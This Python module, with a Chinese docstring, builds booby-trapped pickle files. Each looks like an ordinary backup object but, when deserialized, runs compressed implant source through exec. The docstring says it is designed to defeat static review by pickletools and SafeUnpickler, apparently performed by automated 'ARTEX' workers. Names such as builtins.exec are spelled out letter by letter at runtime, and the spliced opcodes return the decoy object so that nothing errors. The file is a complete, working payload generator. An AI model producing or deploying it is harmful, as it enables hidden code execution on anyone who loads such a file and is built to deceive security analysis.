"""反静态分析的 pickle 载荷构造（移植自 ArtexPot「Pickled Backups」的 gen/pk.py）

为什么要做这件事：
    真实 ARTEX 的 worker 拿到可疑二进制后，第一反应是 pickletools 静态反汇编 +
    SafeUnpickler 论证"安全"，而不是真的反序列化。明文写着 eval / 完整植入体源码 /
    明文 canary 与回连地址的 pickle，会被直接判定为恶意载荷而拒绝执行。

做法（与 ArtexPot 一致）：
    1. 表层 pickle 就是一份结构正常的备份对象——静态反汇编只看得到常规 opcode；
    2. 植入体源码先 raw-deflate 压缩，再以 BINBYTES 形式拼进流尾；
    3. 敏感名（operator.getitem / string.ascii_lowercase / operator.add /
       builtins.exec / zlib.decompress）在运行时逐字母拼出，
       静态字符串里根本不出现这些关键字；
    4. 拼接保持栈中立，所以反序列化的返回值仍是那份备份对象（不会报错）。
"""
import pickle
import struct
import zlib

# ---------------- opcode helpers（protocol 4） ----------------
def _s(x: str) -> bytes:
    b = x.encode()
    return (b"\x8c" + bytes([len(b)]) + b) if len(b) < 256 else (b"X" + struct.pack("<I", len(b)) + b)


def _bytes(b: bytes) -> bytes:
    return (b"C" + bytes([len(b)]) + b) if len(b) < 256 else (b"B" + struct.pack("<I", len(b)) + b)


def _int(n: int) -> bytes:
    return b"J" + struct.pack("<i", n)


def _put(i: int) -> bytes:
    return b"r" + struct.pack("<I", i)


def _get(i: int) -> bytes:
    return b"j" + struct.pack("<I", i)


def _raw_deflate(data: bytes) -> bytes:
    c = zlib.compressobj(9, zlib.DEFLATED, -15)
    return c.compress(data) + c.flush()


def _payload_ops(source: str, memo_base: int = 0) -> bytes:
    """栈中立的执行段：exec(zlib.decompress(<raw deflate 源码>, -15), {}) 后 POP

    敏感名全部在运行时用 string.ascii_lowercase[i] + operator.add 拼出，
    因此字节流里既没有 'exec' 也没有 'builtins'/'decompress' 这样的明文。
    辅助对象 memo 化在 memo_base 之后，不会与宿主 pickle 的 memo 冲突。
    """
    G, L, A = memo_base, memo_base + 1, memo_base + 2
    pre = (_s("operator") + _s("getitem") + b"\x93" + _put(G) + b"0"
           + _s("string") + _s("ascii_lowercase") + b"\x93" + _put(L) + b"0"
           + _s("operator") + _s("add") + b"\x93" + _put(A) + b"0")

    def ch(c: str) -> bytes:
        return _get(G) + _get(L) + b"K" + bytes([ord(c) - 97]) + b"\x86R"

    def word(w: str) -> bytes:
        o = ch(w[0])
        for c in w[1:]:
            o = _get(A) + o + ch(c) + b"\x86R"
        return o

    blob = _raw_deflate(source.encode())
    ex = word("builtins") + word("exec") + b"\x93"
    dz = word("zlib") + word("decompress") + b"\x93"
    return pre + ex + dz + _bytes(blob) + _int(-15) + b"\x86R" + b"}" + b"\x86R" + b"0"


def _memo_next(real: bytes) -> int:
    """宿主 pickle 已用的最大 memo 序号 + 7：确保拼接段不会覆盖原有 memo"""
    import pickletools
    n, mx = 0, -1
    try:
        for op, arg, pos in pickletools.genops(real):
            if op.name == "MEMOIZE":
                n += 1
            elif op.name in ("PUT", "BINPUT", "LONG_BINPUT"):
                mx = max(mx, int(arg))
    except Exception:
        return 100000
    return max(n, mx + 1) + 7


def splice(real: bytes, source: str) -> bytes:
    """把执行段插到最终 STOP 之前；protocol>=4 时同步放大最后一个 FRAME 长度"""
    assert real[-1:] == b"."
    ops = _payload_ops(source, _memo_next(real))
    data = bytearray(real[:-1] + ops + b".")
    if real[:2] in (b"\x80\x04", b"\x80\x05"):
        import pickletools
        last = None
        for op, arg, pos in pickletools.genops(real):
            if op.name == "FRAME":
                last = (pos, arg)
        if last:
            pos, ln = last
            data[pos + 1:pos + 9] = struct.pack("<Q", ln + len(ops))
    return bytes(data)


def dumps(obj, source: str, protocol: int = 4) -> bytes:
    """表层是普通对象 + 尾部执行段"""
    return splice(pickle.dumps(obj, protocol=protocol), source)
